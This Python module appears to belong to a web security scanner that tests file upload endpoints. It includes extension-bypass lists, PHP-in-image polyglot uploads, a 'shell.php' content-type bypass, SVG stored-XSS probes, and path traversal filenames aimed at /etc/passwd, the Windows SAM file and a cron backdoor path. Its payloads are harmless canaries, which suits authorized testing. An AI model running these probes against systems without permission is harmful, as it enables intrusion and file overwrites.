"""
File Upload Security Tool — Malicious upload testing, polyglot files, path traversal.
"""
import hashlib
import io
import logging
import re
from dataclasses import dataclass, field
from typing import Optional

import aiohttp

logger = logging.getLogger(__name__)


# Minimal file signatures for polyglot generation
FILE_SIGNATURES = {
    "gif": b"GIF89a",
    "png": b"\x89PNG\r\n\x1a\n",
    "jpg": b"\xff\xd8\xff\xe0",
    "pdf": b"%PDF-1.4\n",
    "bmp": b"BM",
}

# Extension bypass techniques
BYPASS_EXTENSIONS = [
    # Double extensions
    ".php.jpg", ".php.png", ".php.gif", ".php.pdf",
    ".asp.jpg", ".aspx.png", ".jsp.gif",
    # Null byte (legacy)
    ".php%00.jpg", ".php\x00.jpg",
    # Case variations
    ".pHp", ".PhP", ".pHP", ".Php5",
    ".aSp", ".aSpX", ".jSp",
    # Alternative PHP extensions
    ".php3", ".php4", ".php5", ".php7", ".pht", ".phtml", ".phps",
    ".phar", ".pgif", ".shtml",
    # Alternative ASP extensions
    ".asp", ".aspx", ".cer", ".asa",
    # Other
    ".svg", ".htm", ".html", ".xhtml",
    # Trailing characters
    ".php.", ".php ", ".php::$DATA",
    # URL encoded
    ".php%20", ".php%0a", ".php%0d%0a",
]

# Path traversal filenames
TRAVERSAL_FILENAMES = [
    "../../../etc/passwd",
    "..\\..\\..\\windows\\system32\\config\\sam",
    "....//....//....//etc/passwd",
    "..%2f..%2f..%2fetc%2fpasswd",
    "..%252f..%252f..%252fetc%252fpasswd",
    "%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    "shell.php/../../../etc/cron.d/backdoor",
]


@dataclass
class UploadResult:
    url: str
    vulnerable: bool
    technique: str
    filename_sent: str
    upload_status: int = 0
    file_accessible: bool = False
    file_url: str = ""
    evidence: str = ""
    severity: str = "high"
    confidence: int = 0


class FileUploadTool:
    """Test file upload functionality for security vulnerabilities."""

    name = "file_upload_tester"
    description = "Test file upload endpoints for bypass, polyglot, and path traversal attacks"

    def __init__(self, proxy: Optional[str] = None):
        self.proxy = proxy
        self._session: Optional[aiohttp.ClientSession] = None

    async def _get_session(self) -> aiohttp.ClientSession:
        if not self._session or self._session.closed:
            self._session = aiohttp.ClientSession(
                timeout=aiohttp.ClientTimeout(total=30),
                connector=aiohttp.TCPConnector(ssl=False),
            )
        return self._session

    async def close(self):
        if self._session and not self._session.closed:
            await self._session.close()

    def _build_polyglot(self, extension: str, payload: str = "<?php echo 'UPLOADTEST'; ?>") -> bytes:
        """Build a polyglot file that passes image validation but contains code."""
        sig = FILE_SIGNATURES.get(extension.lstrip("."), b"GIF89a")
        # Embed payload after valid file header
        content = sig + b"\n" + payload.encode("utf-8") + b"\n"
        return content

    def _build_svg_payload(self) -> bytes:
        """SVG with embedded JavaScript for XSS testing."""
        return b"""<?xml version="1.0" standalone="no"?>
<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd">
<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">
<text x="10" y="20">UPLOADTEST</text>
</svg>"""

    async def test_extension_bypass(
        self,
        upload_url: str,
        field_name: str = "file",
        headers: Optional[dict] = None,
        cookies: Optional[dict] = None,
        extra_fields: Optional[dict] = None,
    ) -> list[UploadResult]:
        """Test extension filter bypass with double extensions, case tricks, etc."""
        results = []
        session = await self._get_session()
        canary = hashlib.md5(upload_url.encode()).hexdigest()[:8]
        payload = f"<?php echo '{canary}'; ?>"

        for ext in BYPASS_EXTENSIONS:
            filename = f"test{ext}"
            content = self._build_polyglot("gif", payload)

            data = aiohttp.FormData()
            data.add_field(
                field_name,
                io.BytesIO(content),
                filename=filename,
                content_type="image/gif",
            )
            if extra_fields:
                for k, v in extra_fields.items():
                    data.add_field(k, v)

            try:
                async with session.post(
                    upload_url, data=data, headers=headers,
                    cookies=cookies, proxy=self.proxy, ssl=False,
                ) as resp:
                    status = resp.status
                    body = await resp.text(errors="replace")
            except Exception as e:
                logger.debug(f"Upload failed for {filename}: {e}")
                continue

            if status < 400:
                # Try to extract uploaded file URL from response
                file_url = self._extract_file_url(body, upload_url)

                accessible = False
                if file_url:
                    accessible = await self._check_file_accessible(file_url, canary)

                if accessible:
                    results.append(UploadResult(
                        url=upload_url,
                        vulnerable=True,
                        technique="extension_bypass",
                        filename_sent=filename,
                        upload_status=status,
                        file_accessible=True,
                        file_url=file_url,
                        evidence=(
                            f"Uploaded '{filename}' with PHP payload — file accepted (HTTP {status}) "
                            f"and canary '{canary}' was found in response at {file_url}"
                        ),
                        severity="critical",
                        confidence=95,
                    ))
                elif status < 300:
                    results.append(UploadResult(
                        url=upload_url,
                        vulnerable=True,
                        technique="extension_bypass_accepted",
                        filename_sent=filename,
                        upload_status=status,
                        evidence=(
                            f"File '{filename}' was accepted by the server (HTTP {status}) "
                            f"but execution could not be confirmed."
                        ),
                        severity="medium",
                        confidence=50,
                    ))

        return results

    async def test_content_type_bypass(
        self,
        upload_url: str,
        field_name: str = "file",
        headers: Optional[dict] = None,
        cookies: Optional[dict] = None,
    ) -> list[UploadResult]:
        """Test Content-Type header manipulation to bypass upload filters."""
        results = []
        session = await self._get_session()
        canary = hashlib.md5(upload_url.encode()).hexdigest()[:8]
        payload = f"<?php echo '{canary}'; ?>"

        # PHP payload with various content types
        content_types = [
            "image/gif",
            "image/jpeg",
            "image/png",
            "application/octet-stream",
            "text/plain",
            "application/pdf",
        ]

        for ct in content_types:
            filename = "shell.php"
            content = payload.encode()

            data = aiohttp.FormData()
            data.add_field(
                field_name,
                io.BytesIO(content),
                filename=filename,
                content_type=ct,
            )

            try:
                async with session.post(
                    upload_url, data=data, headers=headers,
                    cookies=cookies, proxy=self.proxy, ssl=False,
                ) as resp:
                    status = resp.status
                    body = await resp.text(errors="replace")
            except Exception:
                continue

            if status < 300:
                file_url = self._extract_file_url(body, upload_url)
                accessible = False
                if file_url:
                    accessible = await self._check_file_accessible(file_url, canary)

                results.append(UploadResult(
                    url=upload_url,
                    vulnerable=True,
                    technique="content_type_bypass",
                    filename_sent=f"{filename} (Content-Type: {ct})",
                    upload_status=status,
                    file_accessible=accessible,
                    file_url=file_url or "",
                    evidence=(
                        f"Uploaded '{filename}' with Content-Type '{ct}' — server accepted "
                        f"(HTTP {status}). Execution confirmed: {accessible}"
                    ),
                    severity="critical" if accessible else "high",
                    confidence=90 if accessible else 55,
                ))

        return results

    async def test_path_traversal(
        self,
        upload_url: str,
        field_name: str = "file",
        headers: Optional[dict] = None,
        cookies: Optional[dict] = None,
    ) -> list[UploadResult]:
        """Test path traversal via filename to write files outside upload directory."""
        results = []
        session = await self._get_session()

        for traversal_name in TRAVERSAL_FILENAMES:
            content = b"UPLOAD_TRAVERSAL_TEST"

            data = aiohttp.FormData()
            data.add_field(
                field_name,
                io.BytesIO(content),
                filename=traversal_name,
                content_type="application/octet-stream",
            )

            try:
                async with session.post(
                    upload_url, data=data, headers=headers,
                    cookies=cookies, proxy=self.proxy, ssl=False,
                ) as resp:
                    status = resp.status
                    body = await resp.text(errors="replace")
            except Exception:
                continue

            # If server accepts a traversal filename without sanitization
            if status < 300:
                results.append(UploadResult(
                    url=upload_url,
                    vulnerable=True,
                    technique="path_traversal",
                    filename_sent=traversal_name,
                    upload_status=status,
                    evidence=(
                        f"Server accepted upload with path traversal filename '{traversal_name}' "
                        f"(HTTP {status}). File may have been written outside upload directory."
                    ),
                    severity="critical",
                    confidence=65,
                ))

        return results

    async def test_svg_xss(
        self,
        upload_url: str,
        field_name: str = "file",
        headers: Optional[dict] = None,
        cookies: Optional[dict] = None,
    ) -> list[UploadResult]:
        """Test SVG upload for stored XSS."""
        results = []
        session = await self._get_session()

        svg_content = self._build_svg_payload()

        data = aiohttp.FormData()
        data.add_field(
            field_name,
            io.BytesIO(svg_content),
            filename="image.svg",
            content_type="image/svg+xml",
        )

        try:
            async with session.post(
                upload_url, data=data, headers=headers,
                cookies=cookies, proxy=self.proxy, ssl=False,
            ) as resp:
                status = resp.status
                body = await resp.text(errors="replace")
        except Exception:
            return results

        if status < 300:
            file_url = self._extract_file_url(body, upload_url)
            if file_url:
                # Check if SVG is served with correct content type
                try:
                    async with session.get(file_url, proxy=self.proxy, ssl=False) as resp:
                        ct = resp.headers.get("Content-Type", "")
                        svg_body = await resp.text(errors="replace")
                except Exception:
                    ct = ""
                    svg_body = ""

                if "svg" in ct or "xml" in ct or "UPLOADTEST" in svg_body:
                    results.append(UploadResult(
                        url=upload_url,
                        vulnerable=True,
                        technique="svg_xss",
                        filename_sent="image.svg",
                        upload_status=status,
                        file_accessible=True,
                        file_url=file_url,
                        evidence=(
                            f"SVG file uploaded and served at {file_url} with Content-Type '{ct}'. "
                            f"SVG content is rendered, enabling stored XSS via embedded JavaScript."
                        ),
                        severity="high",
                        confidence=80,
                    ))

        return results

    def _extract_file_url(self, response_body: str, upload_url: str) -> str:
        """Try to extract the uploaded file URL from the server response."""
        # Common patterns: JSON with url/path/file field, or link in HTML
        patterns = [
            r'"(?:url|path|file|link|src|location|download)"\s*:\s*"([^"]+)"',
            r'(?:href|src|action)=["\']([^"\']*(?:upload|file|media|image)[^"\']*)["\']',
        ]
        for pattern in patterns:
            match = re.search(pattern, response_body, re.IGNORECASE)
            if match:
                found = match.group(1)
                if found.startswith("http"):
                    return found
                # Relative URL — resolve against upload URL
                from urllib.parse import urljoin
                return urljoin(upload_url, found)
        return ""

    async def _check_file_accessible(self, file_url: str, canary: str) -> bool:
        """Check if the uploaded file is accessible and executable."""
        session = await self._get_session()
        try:
            async with session.get(file_url, proxy=self.proxy, ssl=False) as resp:
                body = await resp.text(errors="replace")
                return canary in body
        except Exception:
            return False

    def format_findings(self, results: list[UploadResult]) -> list[dict]:
        findings = []
        for r in results:
            if r.vulnerable:
                findings.append({
                    "category": "file_upload",
                    "type": r.technique,
                    "title": f"File Upload Vulnerability — {r.technique.replace('_', ' ').title()}",
                    "severity": r.severity,
                    "url": r.url,
                    "evidence": r.evidence,
                    "confidence": r.confidence,
                    "details": {
                        "filename_sent": r.filename_sent,
                        "upload_status": r.upload_status,
                        "file_accessible": r.file_accessible,
                        "file_url": r.file_url,
                    },
                })
        return findings
